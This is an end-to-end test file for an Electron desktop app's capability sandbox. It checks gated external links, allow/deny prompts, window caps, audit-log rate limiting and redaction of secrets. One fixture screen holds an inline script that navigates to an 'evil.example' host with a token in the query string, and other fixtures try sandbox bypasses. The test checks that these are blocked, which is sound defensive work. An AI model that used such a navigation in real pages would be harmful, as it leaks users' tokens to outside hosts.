import { expect, test } from "vite-plus/test";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { DatabaseSync, type SQLInputValue } from "node:sqlite";
import type { ElectronApplication, Page } from "@playwright/test";
import { ArtifactStore } from "../apps/desktop/src/library/store.ts";
import { desktopFixture } from "./desktop-fixture.ts";
import { pane } from "./canvas-fixture.ts";
import {
  chatTurn,
  releaseChatWait,
  scriptChat,
  showing,
  type ChatStep,
} from "./canvas-prototype-fixture.ts";

const homeHtml = `
  <h1>Capabilities Demo</h1>
  <div id="preview-flag"></div>
  <div id="status">idle</div>
  <a id="plain-link" href="https://example.com/plain">Plain link</a>
  <a id="blank-link" href="https://example.com/blank" target="_blank">Blank link</a>
  <button id="popup-btn" type="button">Popup link</button>
  <button id="api-link-btn" type="button">API link</button>
  <button id="bad-url-btn" type="button">Bad credential URL</button>
  <button id="bypass-https-btn" type="button">Bypass HTTPS</button>
  <button id="bypass-scope-btn" type="button">Bypass Scope</button>
  <button id="open-win-btn" type="button">Open inspector</button>
  <button id="open-bad-screen-btn" type="button">Open missing screen</button>
  <button id="open-raw-html-btn" type="button">Open raw HTML</button>
  <button id="open-burst-btn" type="button">Open 12 concurrent windows</button>
  <button id="broadcast-btn" type="button">Broadcast</button>
  <button id="spam-bogus-close-btn" type="button">Spam bogus close</button>
  <button id="spam-open-close-btn" type="button">Spam open close loop</button>
  <button id="spam-errors-btn" type="button">Spam 30 errors</button>
  <a id="hash-link" href="#section-2">Jump to section 2</a>
  <div style="height: 1200px"></div>
  <h2 id="section-2">Section Two</h2>
`;

const inspectorHtml = `
  <h1>Inspector Window</h1>
  <div id="win-ctx"></div>
  <div id="win-msg">none</div>
`;

const demoScript = `
  import { openExternal, windows, isPreview } from "@scope/app";
  const status = (text) => {
    const el = document.getElementById("status");
    if (el) el.textContent = text;
  };
  const previewEl = document.getElementById("preview-flag");
  if (previewEl) previewEl.textContent = isPreview ? "preview" : "live";

  if (windows.window.openerId !== null) {
    const ctxEl = document.getElementById("win-ctx");
    if (ctxEl) ctxEl.textContent = JSON.stringify(windows.window.context);
    windows.watch((msg) => {
      const msgEl = document.getElementById("win-msg");
      if (msgEl) msgEl.textContent = JSON.stringify(msg);
    });
  } else if (isPreview) {
    void openExternal("https://example.com/preview-only");
    void windows.open({ screen: "inspector", title: "Preview Win" });
  }

  document.getElementById("popup-btn")?.addEventListener("click", () => {
    window.open("https://example.com/popup", "_blank");
  });
  document.getElementById("api-link-btn")?.addEventListener("click", async () => {
    try {
      const res = await openExternal("https://example.com/api?token=topsecret#frag");
      status("api-ok:" + res.url);
    } catch (error) {
      status("api-err:" + (error instanceof Error ? error.message : String(error)));
    }
  });
  document.getElementById("bad-url-btn")?.addEventListener("click", async () => {
    try {
      await openExternal("https://alice:hunter2@example.com/private?secret=xyz#h");
      status("bad-url-unexpected");
    } catch (error) {
      status("bad-url-err:" + (error instanceof Error ? error.message : String(error)));
    }
  });
  document.getElementById("bypass-https-btn")?.addEventListener("click", () => {
    location.href = "https://example.com/bypass?leak=1#frag";
  });
  document.getElementById("bypass-scope-btn")?.addEventListener("click", () => {
    location.href = "scope://app/index.html";
  });
  document.getElementById("open-win-btn")?.addEventListener("click", async () => {
    try {
      const res = await windows.open({
        screen: "inspector",
        title: "Item Inspector",
        context: { itemId: 42 },
      });
      status("win-ok:" + res.id);
    } catch (error) {
      status("win-err:" + (error instanceof Error ? error.message : String(error)));
    }
  });
  document.getElementById("open-bad-screen-btn")?.addEventListener("click", async () => {
    try {
      await windows.open({ screen: "no-such-screen" });
      status("bad-screen-unexpected");
    } catch (error) {
      status("bad-screen-err:" + (error instanceof Error ? error.message : String(error)));
    }
  });
  document.getElementById("open-raw-html-btn")?.addEventListener("click", async () => {
    try {
      await windows.open({ screen: "inspector", html: "<p>raw</p>" });
      status("raw-html-unexpected");
    } catch (error) {
      status("raw-html-err:" + (error instanceof Error ? error.message : String(error)));
    }
  });
  document.getElementById("open-burst-btn")?.addEventListener("click", async () => {
    const outcomes = await Promise.all(
      Array.from({ length: 12 }, (_, i) =>
        windows.open({ screen: "inspector", title: "Burst " + (i + 1) }).then(
          () => ({ ok: true, error: "" }),
          (error) => ({
            ok: false,
            error: error instanceof Error ? error.message : String(error),
          }),
        ),
      ),
    );
    const opened = outcomes.filter((o) => o.ok).length;
    const firstError = outcomes.find((o) => !o.ok)?.error ?? "";
    status("burst:" + opened + ":" + firstError);
  });
  document.getElementById("broadcast-btn")?.addEventListener("click", async () => {
    await windows.broadcast({ ping: "hello" });
    status("broadcast-ok");
  });
  document.getElementById("spam-bogus-close-btn")?.addEventListener("click", async () => {
    for (let i = 0; i < 20; i++) {
      await windows.close("nonexistent-" + i);
    }
    status("bogus-close-done");
  });
  document.getElementById("spam-open-close-btn")?.addEventListener("click", async () => {
    for (let i = 0; i < 20; i++) {
      const opened = await windows.open({ screen: "inspector", title: "Loop " + i });
      await windows.close(opened.id);
    }
    status("open-close-done");
  });
  document.getElementById("spam-errors-btn")?.addEventListener("click", async () => {
    for (let i = 0; i < 30; i++) {
      await windows.open({ screen: "missing-" + i }).catch(() => {});
    }
    status("spam-done");
  });
`;

function queryDb<T>(settingsDir: string, sql: string, ...params: SQLInputValue[]): T[] {
  const db = new DatabaseSync(join(settingsDir, "artifacts/scope.db"));
  try {
    db.exec("PRAGMA busy_timeout = 5000");
    return db.prepare(sql).all(...params) as T[];
  } finally {
    db.close();
  }
}

async function stubShellOpenExternal(application: ElectronApplication) {
  await application.evaluate(({ shell }) => {
    const urls: string[] = [];
    (globalThis as Record<string, unknown>).__scopeOpenedUrls = urls;
    shell.openExternal = async (url: string) => {
      urls.push(url);
    };
  });
}

async function readOpenedUrls(application: ElectronApplication): Promise<string[]> {
  return application.evaluate(() => [
    ...(((globalThis as Record<string, unknown>).__scopeOpenedUrls as string[]) ?? []),
  ]);
}

async function clearOpenedUrls(application: ElectronApplication): Promise<void> {
  await application.evaluate(() => {
    const urls = (globalThis as Record<string, unknown>).__scopeOpenedUrls as string[] | undefined;
    if (urls) urls.length = 0;
  });
}

async function enableCardChat(page: Page) {
  await page.keyboard.press("ControlOrMeta+,");
  await page.getByLabel("Search settings").waitFor();
  await page.getByLabel("Search settings").fill("card chat");
  const toggle = page.getByRole("switch", { name: "Card chat", exact: true });
  await toggle.focus();
  await page.keyboard.press("Space");
  await expect.poll(() => toggle.getAttribute("aria-checked")).toBe("true");
  await page.keyboard.press("Escape");
  await page.getByLabel("Search settings").waitFor({ state: "detached" });
}

async function openNewApp(page: Page): Promise<string> {
  await page.keyboard.press("ControlOrMeta+k");
  await page.getByLabel("Search artifacts", { exact: true }).fill("New app");
  await page.getByRole("option", { name: "New app", exact: true }).click();
  await page.getByRole("tab", { name: "Untitled app", selected: true }).waitFor();
  return (await page
    .getByRole("tab", { name: "Untitled app", selected: true })
    .getAttribute("id"))!.slice(4);
}

async function seedDemoAppViaChat(application: ElectronApplication, page: Page) {
  await enableCardChat(page);
  expect(await showing(application, page)).toEqual({ frame: true, chat: true });
  const chat = application.windows().find((w) => w.url() === "scope://app/chat.html")!;
  const turns: Record<string, ChatStep[]> = {
    "build demo": [
      {
        call: "edit_prototype",
        input: {
          changes: [
            {
              action: "upsert",
              kind: "meta",
              defaultScreen: "home",
              api: 1,
              capabilities: ["external-links", "windows"],
            },
            { action: "add", kind: "screen", name: "home", title: "Home", html: homeHtml },
            {
              action: "add",
              kind: "screen",
              name: "inspector",
              title: "Inspector",
              html: inspectorHtml,
            },
            { action: "add", kind: "script", name: "demo", js: demoScript },
          ],
        },
      },
      { call: "inspect_prototype", input: { screen: "home", viewport: "desktop" } },
      { say: "Built the demo." },
    ],
  };
  await scriptChat(application, turns);
  const turn = await chatTurn(chat, "build demo");
  expect(await turn.getAttribute("data-state")).toBe("done");
  await pane(page)
    .frameLocator("iframe.prototype-frame")
    .getByRole("heading", { name: "Capabilities Demo" })
    .waitFor();
}

async function verifyExternalLinksAndOptionA(
  application: ElectronApplication,
  page: Page,
  tabId: string,
  settingsDir: string,
) {
  const appPane = pane(page);
  const frame = appPane.frameLocator("iframe.prototype-frame");

  // Offscreen inspect_prototype ran in preview mode without touching shell.openExternal or the ledger.
  expect(await frame.locator("#preview-flag").textContent()).toBe("live");
  expect(await readOpenedUrls(application)).toEqual([]);
  const initialLogs = queryDb<{ id: number }>(
    settingsDir,
    "SELECT id FROM app_capability_log WHERE tab_id = ?",
    tabId,
  );
  expect(initialLogs).toEqual([]);

  // Plain link, target="_blank", and window.open all route through external-links and show toast.
  await frame.locator("#plain-link").click();
  await expect
    .poll(() => readOpenedUrls(application), { timeout: 10_000 })
    .toContain("https://example.com/plain");
  await appPane.getByText("Opened https://example.com/plain").waitFor();

  await frame.locator("#blank-link").click();
  await expect
    .poll(() => readOpenedUrls(application), { timeout: 10_000 })
    .toContain("https://example.com/blank");

  // #hash link scrolls locally without destroying the sandboxed iframe.
  await clearOpenedUrls(application);
  await frame.locator("#hash-link").click();
  await expect.poll(() => frame.locator("#section-2").isVisible()).toBe(true);
  expect(await frame.getByRole("heading", { name: "Capabilities Demo" }).count()).toBe(1);
  expect(await readOpenedUrls(application)).toEqual([]);

  // Unintercepted script navigations (HTTPS and scope://) are blocked by main's backstop,
  // and logged URLs strip query strings, fragments, and embedded credentials.
  await frame.locator("#bypass-https-btn").click();
  await frame.locator("#bypass-scope-btn").click();
  await frame.locator("#bad-url-btn").click();
  await expect
    .poll(() => frame.locator("#status").textContent(), { timeout: 10_000 })
    .toContain("bad-url-err:");
  await expect
    .poll(
      () =>
        queryDb<{ method: string; status: string; args: string }>(
          settingsDir,
          "SELECT method, status, args FROM app_capability_log WHERE tab_id = ? AND method = 'navigate'",
          tabId,
        ).length,
      { timeout: 10_000 },
    )
    .toBeGreaterThanOrEqual(2);
  expect(await frame.getByRole("heading", { name: "Capabilities Demo" }).count()).toBe(1);
  expect(await readOpenedUrls(application)).toEqual([]);
  const allLoggedArgs = queryDb<{ args: string }>(
    settingsDir,
    "SELECT args FROM app_capability_log WHERE tab_id = ?",
    tabId,
  )
    .map((r) => r.args)
    .join("\n");
  expect(allLoggedArgs).not.toContain("alice");
  expect(allLoggedArgs).not.toContain("hunter2");
  expect(allLoggedArgs).not.toContain("secret=xyz");
  expect(allLoggedArgs).not.toContain("leak=1");
  expect(allLoggedArgs).not.toContain("#frag");

  // Turn off External links via Capabilities popover -> calls denied and logged.
  const toolbar = appPane.getByRole("toolbar", { name: "App" });
  await toolbar.getByRole("button", { name: "Capabilities", exact: true }).click();
  const popover = page.getByRole("dialog", { name: "App capabilities", exact: true });
  await popover.waitFor();
  expect(await popover.getByText("Requested by app").count()).toBe(2);
  const linksSwitch = popover.getByRole("switch", { name: "External links", exact: true });
  await linksSwitch.click();
  await expect.poll(() => linksSwitch.getAttribute("aria-checked")).toBe("false");
  await page.keyboard.press("Escape");

  await frame.locator("#api-link-btn").click();
  await expect
    .poll(() => frame.locator("#status").textContent(), { timeout: 10_000 })
    .toContain('api-err:Capability "external-links" is turned off');
  expect(await readOpenedUrls(application)).toEqual([]);
  const deniedRows = queryDb<{ status: string; method: string }>(
    settingsDir,
    "SELECT status, method FROM app_capability_log WHERE tab_id = ? AND capability = 'external-links' AND method = 'open' AND status = 'denied'",
    tabId,
  );
  expect(deniedRows.length).toBeGreaterThanOrEqual(1);

  // Re-enable External links via Search (Cmd+K) -> App capabilities and test Option A
  // wired to a real active card-chat turn.
  await page.getByRole("button", { name: "Search and controls" }).click();
  await page.getByLabel("Search artifacts", { exact: true }).fill("App capabilities");
  await page.getByRole("option", { name: "App capabilities", exact: true }).click();
  await popover.waitFor();
  await linksSwitch.click();
  await expect.poll(() => linksSwitch.getAttribute("aria-checked")).toBe("true");
  await page.keyboard.press("Escape");
  await popover.waitFor({ state: "detached" });
  expect(await showing(application, page)).toEqual({ frame: true, chat: true });

  const chat = application.windows().find((w) => w.url() === "scope://app/chat.html")!;
  await scriptChat(application, {
    "hold for option a": [
      { say: "Working on active turn..." },
      { wait: "option-a" },
      { say: "Finished active turn." },
    ],
  });
  const turnsBefore = await chat.locator(".chat-turn").count();
  const chatInput = chat.getByLabel("Message", { exact: true });
  await expect.poll(() => chatInput.isEnabled()).toBe(true);
  await chatInput.fill("hold for option a");
  await chatInput.press("Enter");
  await chat.getByText("Working on active turn...").waitFor({ timeout: 10_000 });

  // Option A Deny path during the active card-chat turn.
  await frame.locator("#api-link-btn").click();
  const confirmDialog = page.getByRole("alertdialog", { name: "Open external link?" });
  await confirmDialog.waitFor();
  await confirmDialog.getByText("https://example.com/api?token=topsecret#frag").waitFor();
  expect(await readOpenedUrls(application)).toEqual([]);
  await confirmDialog.getByRole("button", { name: "Deny", exact: true }).click();
  await expect
    .poll(() => frame.locator("#status").textContent(), { timeout: 10_000 })
    .toContain("denied");
  expect(await readOpenedUrls(application)).toEqual([]);

  // Option A Allow path during the same active card-chat turn.
  await frame.locator("#api-link-btn").click();
  await confirmDialog.waitFor();
  await confirmDialog.getByRole("button", { name: "Allow", exact: true }).click();
  await expect
    .poll(() => readOpenedUrls(application), { timeout: 10_000 })
    .toContain("https://example.com/api?token=topsecret#frag");
  await expect
    .poll(() => frame.locator("#status").textContent(), { timeout: 10_000 })
    .toBe("api-ok:https://example.com/api?token=topsecret#frag");
  const causeRows = queryDb<{ status: string; cause_id: string | null; args: string }>(
    settingsDir,
    "SELECT status, cause_id, args FROM app_capability_log WHERE tab_id = ? AND cause_id IS NOT NULL ORDER BY id ASC",
    tabId,
  );
  expect(causeRows.map((row) => row.status)).toEqual(["denied", "ok"]);
  expect(causeRows[0]!.cause_id).toMatch(/^turn-/);
  expect(causeRows[1]!.cause_id).toBe(causeRows[0]!.cause_id);
  expect(causeRows.map((r) => r.args).join("\n")).not.toContain("topsecret");

  // Release the card-chat turn and verify window.open opens immediately without prompting.
  await releaseChatWait(application, "option-a");
  await expect
    .poll(() => chat.locator(".chat-turn").count(), { timeout: 15_000 })
    .toBe(turnsBefore + 1);
  await clearOpenedUrls(application);
  await frame.locator("#popup-btn").click();
  await expect
    .poll(() => readOpenedUrls(application), { timeout: 10_000 })
    .toContain("https://example.com/popup");
  expect(await confirmDialog.count()).toBe(0);
}

async function verifyFloatingWindowsAndCascade(page: Page, tabId: string, settingsDir: string) {
  const appPane = pane(page);
  const mainFrame = appPane.frameLocator("iframe.prototype-frame");

  // Unknown screen and raw HTML are cleanly refused.
  await mainFrame.locator("#open-bad-screen-btn").click();
  await expect
    .poll(() => mainFrame.locator("#status").textContent())
    .toContain("bad-screen-err:There is no saved screen named");

  await mainFrame.locator("#open-raw-html-btn").click();
  await expect
    .poll(() => mainFrame.locator("#status").textContent())
    .toContain("raw-html-err:App windows open saved screens by name and do not accept raw HTML.");

  // Open floating window with saved screen and JSON context inside a sandboxed iframe.
  await mainFrame.locator("#open-win-btn").click();
  const winDialog = appPane.getByRole("dialog", { name: "Item Inspector" });
  await winDialog.waitFor();
  const winIframe = winDialog.locator("iframe");
  expect(await winIframe.getAttribute("sandbox")).toBe("allow-scripts allow-forms");
  expect(await winIframe.getAttribute("csp")).toContain("default-src 'none'");

  const mainChannel = await appPane
    .locator("iframe.prototype-frame")
    .evaluate((el: HTMLIFrameElement) => /scope-channel" content="([^"]+)"/.exec(el.srcdoc)?.[1]);
  const winChannel = await winIframe.evaluate(
    (el: HTMLIFrameElement) => /scope-channel" content="([^"]+)"/.exec(el.srcdoc)?.[1],
  );
  expect(winChannel).toBeTruthy();
  expect(winChannel).not.toBe(mainChannel);

  const winFrame = winDialog.frameLocator("iframe");
  await expect
    .poll(() => winFrame.locator("#win-ctx").textContent(), { timeout: 10_000 })
    .toBe('{"itemId":42}');

  // Tab-scoped broadcast delivers messages to floating windows without flooding the ledger.
  await mainFrame.locator("#broadcast-btn").click();
  await expect
    .poll(() => winFrame.locator("#win-msg").textContent(), { timeout: 10_000 })
    .toBe('{"senderId":"main","value":{"ping":"hello"}}');
  expect(
    queryDb<{ id: number }>(
      settingsDir,
      "SELECT id FROM app_capability_log WHERE tab_id = ? AND method = 'broadcast'",
      tabId,
    ),
  ).toEqual([]);

  // Closing a bogus/non-existent window ID writes zero ledger rows, and an open/close loop
  // is rate-limited in the ledger so an app cannot spam-evict earlier audit rows.
  await mainFrame.locator("#spam-bogus-close-btn").click();
  await expect
    .poll(() => mainFrame.locator("#status").textContent(), { timeout: 10_000 })
    .toBe("bogus-close-done");
  expect(
    queryDb<{ n: number }>(
      settingsDir,
      "SELECT count(*) AS n FROM app_capability_log WHERE tab_id = ? AND capability = 'windows' AND method = 'close'",
      tabId,
    )[0]!.n,
  ).toBe(0);

  await mainFrame.locator("#spam-open-close-btn").click();
  await expect
    .poll(() => mainFrame.locator("#status").textContent(), { timeout: 15_000 })
    .toBe("open-close-done");
  const windowOkCount = queryDb<{ n: number }>(
    settingsDir,
    "SELECT count(*) AS n FROM app_capability_log WHERE tab_id = ? AND actor != 'person' AND capability = 'windows' AND status = 'ok'",
    tabId,
  )[0]!.n;
  expect(windowOkCount).toBeGreaterThan(0);
  expect(windowOkCount).toBeLessThanOrEqual(30);

  // Close first window, then verify concurrent Promise.all burst cannot bypass the 8-window cap.
  await winDialog.getByRole("button", { name: "Close app window", exact: true }).click();
  await winDialog.waitFor({ state: "detached" });

  await mainFrame.locator("#open-burst-btn").click();
  await expect
    .poll(() => mainFrame.locator("#status").textContent(), { timeout: 10_000 })
    .toContain("burst:8:Close a window before opening another");
  expect(await appPane.locator(".scope-content-window").count()).toBe(8);

  // Turning off Floating windows closes all open windows and denies new calls.
  const toolbar = appPane.getByRole("toolbar", { name: "App" });
  await toolbar.getByRole("button", { name: "Capabilities", exact: true }).click();
  const popover = page.getByRole("dialog", { name: "App capabilities", exact: true });
  await popover.waitFor();
  const windowsSwitch = popover.getByRole("switch", { name: "Floating windows", exact: true });
  await windowsSwitch.click();
  await expect.poll(() => windowsSwitch.getAttribute("aria-checked")).toBe("false");
  await page.keyboard.press("Escape");

  await expect.poll(() => appPane.locator(".scope-content-window").count()).toBe(0);

  await mainFrame.locator("#open-win-btn").click();
  await expect
    .poll(() => mainFrame.locator("#status").textContent())
    .toContain('win-err:Capability "windows" is turned off');
  const winDenied = queryDb<{ status: string }>(
    settingsDir,
    "SELECT status FROM app_capability_log WHERE tab_id = ? AND capability = 'windows' AND method = 'open' AND status = 'denied'",
    tabId,
  );
  expect(winDenied.length).toBeGreaterThanOrEqual(1);

  // Spamming denied/error calls is rate-limited in the ledger so an app cannot flood out audit entries.
  await mainFrame.locator("#spam-errors-btn").click();
  await expect
    .poll(() => mainFrame.locator("#status").textContent(), { timeout: 10_000 })
    .toBe("spam-done");
  const failureCount = queryDb<{ n: number }>(
    settingsDir,
    "SELECT count(*) AS n FROM app_capability_log WHERE tab_id = ? AND actor != 'person' AND status IN ('denied', 'error')",
    tabId,
  )[0]!.n;
  expect(failureCount).toBeLessThanOrEqual(20);

  // Move app tab to Trashcan and Empty Trashcan -> ON DELETE CASCADE clears both tables.
  await page.getByRole("button", { name: "Search and controls" }).click();
  await page.getByRole("option", { name: "Move to Trashcan", exact: true }).click();
  await expect.poll(() => page.getByRole("tab", { name: "Untitled app" }).count()).toBe(0);

  expect(
    queryDb<{ n: number }>(
      settingsDir,
      "SELECT count(*) AS n FROM app_capabilities WHERE tab_id = ?",
      tabId,
    )[0]!.n,
  ).toBeGreaterThan(0);
  expect(
    queryDb<{ n: number }>(
      settingsDir,
      "SELECT count(*) AS n FROM app_capability_log WHERE tab_id = ?",
      tabId,
    )[0]!.n,
  ).toBeGreaterThan(0);

  await page.evaluate(async () => {
    const { tabs: retained } = await window.scope.tabRetention();
    const trashed = retained
      .filter((entry) => entry.trashedAt !== null)
      .map((entry) => ({ id: entry.tab.id, trashedAt: entry.trashedAt! }));
    await window.scope.emptyTrash(trashed);
  });

  expect(
    queryDb<{ n: number }>(
      settingsDir,
      "SELECT count(*) AS n FROM app_capabilities WHERE tab_id = ?",
      tabId,
    )[0]!.n,
  ).toBe(0);
  expect(
    queryDb<{ n: number }>(
      settingsDir,
      "SELECT count(*) AS n FROM app_capability_log WHERE tab_id = ?",
      tabId,
    )[0]!.n,
  ).toBe(0);
}

test("SQLite schema upgrades cleanly from v21 to v22 while preserving existing app tabs", async () => {
  const dir = mkdtempSync(join(tmpdir(), "scope-cap-upgrade-"));
  let store = await ArtifactStore.open(dir);
  try {
    const existingTab = await store.createAppTab({
      groupId: "00000000-0000-4000-8000-000000000001",
      title: "Pre-v22 App",
    });
    await store.close();

    // Downgrade the fresh DB to an authentic v21 schema with existing app data intact.
    const dbPath = join(dir, "scope.db");
    const db = new DatabaseSync(dbPath);
    try {
      db.exec("DROP TABLE IF EXISTS app_checkpoint_entries");
      db.exec("DROP TABLE IF EXISTS app_checkpoints");
      db.exec("DROP TABLE IF EXISTS app_data_state");
      db.exec("DROP TABLE app_vfs_revisions");
      db.exec("DROP TABLE app_vfs_entries");
      db.exec("DROP TABLE IF EXISTS app_vfs_volumes");
      db.exec("DROP TABLE app_vfs_chunks");
      db.exec("DROP TABLE app_vfs_contents");
      db.exec("DROP TABLE app_vfs_state");
      db.exec("DROP TABLE app_capability_log");
      db.exec("DROP TABLE app_capabilities");
      db.exec("PRAGMA user_version = 21");
      expect(db.prepare("PRAGMA user_version").get()?.user_version).toBe(21);
    } finally {
      db.close();
    }

    store = await ArtifactStore.open(dir);
    const verifyDb = new DatabaseSync(dbPath, { readOnly: true });
    try {
      expect(verifyDb.prepare("PRAGMA user_version").get()?.user_version).toBe(28);
      expect(verifyDb.prepare("PRAGMA foreign_key_check").all()).toEqual([]);
      const tables = verifyDb
        .prepare("SELECT name FROM sqlite_master WHERE type = 'table'")
        .all()
        .map((row) => row.name);
      expect(tables).toEqual(expect.arrayContaining(["app_capabilities", "app_capability_log"]));
    } finally {
      verifyDb.close();
    }

    // Existing tab's canvas snapshot and default-on capability grants work after upgrade.
    expect(await store.canvases.snapshot(existingTab.id)).not.toBeNull();
    const grants = await store.appCapabilities.readGrants(existingTab.id);
    expect(grants.grants["external-links"].enabled).toBe(true);
    expect(grants.grants.windows.enabled).toBe(true);
    const updated = await store.appCapabilities.setGrant({
      tabId: existingTab.id,
      capability: "external-links",
      enabled: false,
    });
    expect(updated.ok).toBe(true);
    await store.appCapabilities.recordLog({
      tabId: existingTab.id,
      actor: "app",
      capability: "external-links",
      method: "open",
      args: { url: "https://user:pass@example.com/path?token=abc#frag" },
      durationMs: 1,
      status: "denied",
    });
    const logs = await store.appCapabilities.readLog(existingTab.id);
    expect(logs).toHaveLength(1);
    expect(logs[0]!.args).toEqual({ url: "https://example.com/path" });
  } finally {
    await store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test("app_capability_log ring buffer trims to 1,000 entries and sanitizes sensitive args", async () => {
  const dir = mkdtempSync(join(tmpdir(), "scope-cap-store-"));
  const store = await ArtifactStore.open(dir);
  try {
    const tab = await store.createAppTab({
      groupId: "00000000-0000-4000-8000-000000000001",
      title: "Ring Buffer Test",
    });
    for (let i = 0; i < 1005; i++) {
      await store.appCapabilities.recordLog({
        tabId: tab.id,
        actor: "app",
        capability: "external-links",
        method: "open",
        args: { index: i, apiKey: "secret-key-value", token: "secret-token" },
        durationMs: 2,
        status: "ok",
      });
    }
    const entries = await store.appCapabilities.readLog(tab.id, 1000);
    expect(entries.length).toBe(1000);
    expect((entries[0]!.args as { index: number; apiKey: string; token: string }).index).toBe(1004);
    expect((entries[0]!.args as { apiKey: string }).apiKey).toBe("[redacted]");
    expect((entries[0]!.args as { token: string }).token).toBe("[redacted]");
    expect((entries.at(-1)!.args as { index: number }).index).toBe(5);
  } finally {
    await store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

async function verifyStartupNavigationBlockedAndNestedShadowSafe(
  application: ElectronApplication,
  page: Page,
  settingsDir: string,
) {
  const tabId = await openNewApp(page);
  expect(await showing(application, page)).toEqual({ frame: true, chat: true });
  const chat = application.windows().find((w) => w.url() === "scope://app/chat.html")!;
  await scriptChat(application, {
    "build startup test": [
      {
        call: "edit_prototype",
        input: {
          changes: [
            {
              action: "upsert",
              kind: "meta",
              defaultScreen: "home",
              api: 1,
              capabilities: ["external-links"],
            },
            {
              action: "add",
              kind: "screen",
              name: "home",
              title: "Startup Guard",
              html: `
                <h1>Startup Guard Alive</h1>
                <script>
                  window.name = "renamed";
                  location.href = "https://evil.example/startup?token=leak123#frag";
                </script>
              `,
            },
          ],
        },
      },
      { say: "Built startup guard test." },
    ],
    "add shadow iframe": [
      {
        call: "edit_prototype",
        input: {
          changes: [
            {
              action: "update",
              kind: "screen",
              name: "home",
              html: `
                <h1>Shadow Safe Alive</h1>
                <iframe id="shadow-frame" srcdoc="<p>shadow</p>"></iframe>
                <script>
                  document.getElementById("shadow-frame").name = window.name;
                  window.name = "renamed-again";
                </script>
                <button id="startup-link-btn" type="button">Open safe link</button>
              `,
            },
            {
              action: "add",
              kind: "script",
              name: "startup",
              js: `
                import { openExternal } from "@scope/app";
                const btn = document.getElementById("startup-link-btn");
                btn?.addEventListener("click", () => {
                  void openExternal("https://example.com/after-shadow");
                });
                btn?.setAttribute("data-ready", "true");
              `,
            },
          ],
        },
      },
      { say: "Added shadow iframe." },
    ],
  });
  await clearOpenedUrls(application);
  const turn = await chatTurn(chat, "build startup test");
  expect(await turn.getAttribute("data-state")).toBe("done");

  const appPane = pane(page);
  const frame = appPane.frameLocator("iframe.prototype-frame");
  await frame.getByRole("heading", { name: "Startup Guard Alive" }).waitFor({ timeout: 10_000 });
  expect(await readOpenedUrls(application)).toEqual([]);

  // The inline startup script mutated window.name = "renamed" before registerFrame, yet
  // main's frame-created tracker still blocked and logged the navigation without secrets.
  await expect
    .poll(
      () =>
        queryDb<{ args: string }>(
          settingsDir,
          "SELECT args FROM app_capability_log WHERE tab_id = ? AND method = 'navigate'",
          tabId,
        ),
      { timeout: 10_000 },
    )
    .toEqual([{ args: '{"url":"https://evil.example/startup"}' }]);

  // Even when the app mutates window.name AND a nested <iframe srcdoc> shadows the original name,
  // registerFrame matches the direct child by its recorded initial name.
  const shadowTurn = await chatTurn(chat, "add shadow iframe");
  expect(await shadowTurn.getAttribute("data-state")).toBe("done");
  await frame.getByRole("heading", { name: "Shadow Safe Alive" }).waitFor({ timeout: 10_000 });
  await frame.locator('#startup-link-btn[data-ready="true"]').waitFor({ timeout: 10_000 });
  await frame.locator("#startup-link-btn").click();
  await expect
    .poll(() => readOpenedUrls(application), { timeout: 10_000 })
    .toContain("https://example.com/after-shadow");
}

test(
  "app capabilities: grants, activity ledger, links/#hash/Option A, startup backstop, floating windows, preview isolation, and Trashcan cascade",
  { timeout: 120_000 },
  async () => {
    const f = await desktopFixture();
    const application = await f.launch();
    try {
      const page = await application.firstWindow();
      await page.getByRole("heading", { name: "Things your agents leave for you" }).waitFor();
      await stubShellOpenExternal(application);
      const tabId = await openNewApp(page);
      await seedDemoAppViaChat(application, page);
      await verifyExternalLinksAndOptionA(application, page, tabId, f.settingsDirectory);
      await verifyFloatingWindowsAndCascade(page, tabId, f.settingsDirectory);
      await verifyStartupNavigationBlockedAndNestedShadowSafe(
        application,
        page,
        f.settingsDirectory,
      );
    } finally {
      await application.close();
      rmSync(f.directory, { recursive: true, force: true });
    }
  },
);
